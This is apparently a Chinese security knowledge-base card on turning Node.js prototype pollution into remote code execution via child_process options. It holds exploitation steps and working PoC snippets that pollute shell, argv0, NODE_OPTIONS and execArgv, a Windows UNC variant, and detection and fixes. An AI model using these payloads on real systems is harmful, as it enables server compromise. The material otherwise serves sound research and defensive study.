---
id: web-nodejs-prototype-pollution-child-process-options-argv0-cmdline-rce
title: 原型链污染 child_process 选项到 RCE：argv0 承载代码经 /proc/self/cmdline 被 NODE_OPTIONS 预加载，shell=/proc/self/exe 维持启动
type: scenario
domain: web
path: web/nodejs/prototype-pollution
technique: prototype-pollution-child-process-options-argv0-cmdline-rce
tags:
- nodejs
- prototype-pollution
- child-process
- node-options
- argv0
- proc-self-cmdline
- shell
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1158
  verified_at: '2026-12-13T13:09:40+08:00'
  notes: 已对照原文全文与4张图片核对；child_process选项污染矩阵、environ顺序问题、cmdline/shell/argv0链与图片一致；原文未给明确受损版本号，未填版本
url: /docs/web/nodejs/prototype-pollution/web-nodejs-prototype-pollution-child-process-options-argv0-cmdline-rce/
draft: false
kb_aliases:
- PP2RCE
- child_process 选项污染
- NODE_OPTIONS --require
- /proc/self/cmdline 预加载
- argv0 载荷
- shell 选项劫持
- /proc/self/environ 顺序问题
- execArgv 污染
---

# 一句话结论

当应用存在原型链污染、之后又调用 `child_process` 的 `exec/spawn/fork/execSync` 等函数时，污染 `Object.prototype` 上的 `shell`、`argv0`、`env`（含 `NODE_OPTIONS`）会被子进程当作调用方选项读取；典型载荷把 `shell` 设为 `/proc/self/exe`、`argv0` 设为一段以 `//` 结尾的 JS、`NODE_OPTIONS` 设为 `--require /proc/self/cmdline`，使 Node 以自身为 shell 启动新进程并从 `/proc/self/cmdline` 预加载攻击者代码，实现任意命令执行。

# 原理

- **选项经原型链读取**：`child_process` 各函数从 `options` 参数读取 `shell`、`argv0`、`env`、`execPath`、`execArgv`、`input` 等字段。`options` 若是普通对象（或内部先展开成普通对象），属性查找沿 `Object.prototype` 进行，原型上被污染的同名字段会被当作调用方选项。省略 `options` 时，新版 Node 用 null 原型的默认值兜底，单独污染 `spawn` 会失效；但调用方显式传入普通 options 对象（哪怕只含 `cwd`）或在旧版本 Node 上，污染重新可见。`exec/execSync` 一系内部会把 options 展开成新普通对象，即便调用时省略 options 仍受原型污染影响（原文矩阵标注为 kEmptyObject 修复后仍可用）。
- **env 继承**：`options.env` 缺省时子进程环境由 `process.env` 构造，构造过程按可枚举属性遍历；`Object.prototype` 上被污染的可枚举 `NODE_OPTIONS` 会进入子进程环境。因此无需代码显式合并请求数据，污染原型本身即可注入环境变量。
- **NODE_OPTIONS 预加载**：Node 启动时解析 `NODE_OPTIONS`，`--require`/`-r` 允许在主模块前 `require` 任意文件。把它设为 `--require /proc/self/environ` 或 `--require /proc/self/cmdline`，就是让新 Node 进程把自身的内核文件当模块加载。
- **environ 技巧与顺序问题**：`/proc/self/environ` 内容为 `KEY=VALUE\0KEY=VALUE\0...`，没有换行。要成为合法 JS，须让攻击者可控内容位于行首、并以 `//` 注释掉其后所有字节（NUL 不是行终止符，仍在注释内）。常见做法是额外注入一个 payload 环境变量（如 `EVIL=code//`）并配 `NODE_OPTIONS=--require /proc/self/environ`。但现代 Node 总把 `NODE_OPTIONS` 放在 environ 首位，文件开头变成 `NODE_OPTIONS=--require...`，直接语法错误，environ 技巧因此不可靠；`exec` 一系还存在 `options.env` 为 null 导致无法构造首个环境变量的问题。
- **cmdline 技巧**：`/proc/self/cmdline` 以 `argv0` 开头，而 `argv0` 可由污染选项直接控制。把 payload 放进 `argv0`、末尾加 `//`，文件即以 payload 开头，后面的 `-c`、命令字符串、NUL 全部被注释掉，Node 预加载 cmdline 时执行 payload。
- **为什么必须配 shell**：`argv0` 被替换后，原本要执行的程序名不再是有效路径，进程创建会失败。把 `options.shell` 设为 `/proc/self/exe`（当前 Node 可执行文件），`child_process` 以 `shell -c "command"` 形式启动，新进程的可执行文件仍是 Node，`NODE_OPTIONS` 生效、`argv0` 进入 cmdline 首位。等价于 `execve("/proc/self/exe", ["<js>//", "-c", "command"], {NODE_OPTIONS:"--require /proc/self/cmdline"})`。
- **Windows 变体**：把 `shell`/`execPath` 指向 `\\127.0.0.1\C$\Windows\System32\calc.exe` 这类 UNC 路径（WebDAV/共享可加载的 exe），即可让 `spawn/exec/execSync` 执行攻击者指定的程序，不依赖 `/proc`。

# 触发条件

- 存在能写 `Object.prototype` 的污染源（递归 merge/clone、按用户键二层赋值等），能写入 `shell`、`argv0`、`env`、`NODE_OPTIONS` 之一。
- 业务调用 `child_process` 且 options 未做白名单或 null 原型保护：新版本 Node 下需调用方显式传普通 options 对象（或走 env 继承路径）；旧版本省略 options 也可。
- Linux 目标（依赖 `/proc/self/exe`、`/proc/self/cmdline`、`/proc/self/environ`），子进程是 Node 运行时，`NODE_OPTIONS` 未被清理。
- 触发接口可访问，子进程结果可观测（stdout 回显、反弹 shell、写入可读位置）。

# 利用步骤

1. 验证污染：提交 `{"__proto__":{"x":1}}` 与 `{"constructor":{"prototype":{"x":1}}}`，观察新对象是否继承 `x`。
2. 定位 `child_process` 调用点与选项形态（`exec/spawn/fork/execSync`；调用是否显式传 options），据此选择 cmdline 或 environ 路线。
3. 投毒：`shell=/proc/self/exe`、`argv0="<js 代码>//"`、`NODE_OPTIONS="--require /proc/self/cmdline"`；命令执行结果在 payload 内用 `execSync` 捕获后输出或外带。
4. 触发子进程调用（健康检查、`whoami` 路由等），确认回显/回连。
5. 按目标环境换用变体：`fork` 用 `execPath+execArgv`、`execFileSync/execSync` 用 vim stdin 技巧、Windows 用 UNC shell；environ 路线仅在能控制环境变量顺序时使用。

# PoC

```javascript
// exec：污染后调用 exec('anything')
p = {};
p.__proto__.shell = "/proc/self/exe";
p.__proto__.argv0 = "console.log(require('child_process').execSync('id').toString())//";
p.__proto__.NODE_OPTIONS = "--require /proc/self/cmdline";
require('child_process').exec('something');
```

```javascript
// fork：execPath/execArgv 直接指向 /bin/sh
b = {};
b.__proto__.execPath = "/bin/sh";
b.__proto__.argv0 = "/bin/sh";
b.__proto__.execArgv = ["-c", "id"];
require('child_process').fork('./any.js');
```

```javascript
// execSync/execFileSync：vim 当 shell，stdin 输入 :! 命令
p = {};
p.__proto__.shell = "/usr/bin/vim";
p.__proto__.argv0 = "/usr/bin/vim";
p.__proto__.input = ":!{id}\n";
require('child_process').execSync('something');
```

# 变体与关联

- **函数矩阵（原文实测标注）**：
  - `exec`：cmdline 技巧可用（kEmptyObject 修复后仍可用）；environ 技巧不可用（`options.env` 为 null，无法构造首个环境变量）；Windows 用 UNC `shell`。
  - `fork`：environ、cmdline、execArgv 三路均可用（execArgv 仅 fork 有）；Windows 用 UNC `execPath`。
  - `spawn`：environ/cmdline 需配合 `shell`+`argv0`，kEmptyObject 修复后省略 options 不再生效，调用方传显式 options（如 `{"cwd":"/tmp"}`）可恢复。
  - `execFileSync`/`execSync`：environ（配 shell/argv0）、cmdline、stdin 三路均可用；Windows 用 UNC `shell`。
- **environ 顺序变体**：payload 环境变量排在 `NODE_OPTIONS` 之前才成立；无法控制顺序时改用 cmdline。
- **关联**：[[web-nodejs-prototype-pollution-node-options-preload-rce]]、[[web-nodejs-prototype-pollution-node-options-require-flag]]（污染 NODE_OPTIONS 让 spawn('node') 预加载 `/flag`，属 env 继承路线的读文件利用）；[[web-nodejs-proto-numeric-key-childprocess-options-injection-rce]]（数字键 `args[pos]` 绕过补丁后交给本卡 gadget）；[[web-nodejs-prototype-pollution-forin-inherited-command-exec]]、[[web-nodejs-prototype-pollution-library-sinks]]。
- **边界**：options 在读取前做字段白名单/`Object.create(null)` 重建、子进程环境显式删除 `NODE_OPTIONS`、目标无 Node 可执行文件、`/proc` 不可用时，对应变体失效。

# 检测与防御

- **检测**：请求体出现 `__proto__`/`constructor`/`prototype` 且携带 `shell`/`argv0`/`NODE_OPTIONS`；子进程命令行首参数是 JS 代码；子进程环境出现异常 `NODE_OPTIONS`；stderr 出现包含 `/proc/self` 或文件内容的 `SyntaxError`。
- **修复**：污染源拒绝 `__proto__`/`constructor`/`prototype`；child_process 的 options 在读取前用 `Object.create(null)` + 字段白名单构造；子进程 env 显式最小化并删除 `NODE_OPTIONS`、`NODE_PATH`、`LD_PRELOAD` 等危险变量；避免使用 `shell` 选项。
- **加固**：`Object.freeze(Object.prototype)` 作纵深；子进程低权限运行并限制可执行文件；监控子进程树与异常环境变量。
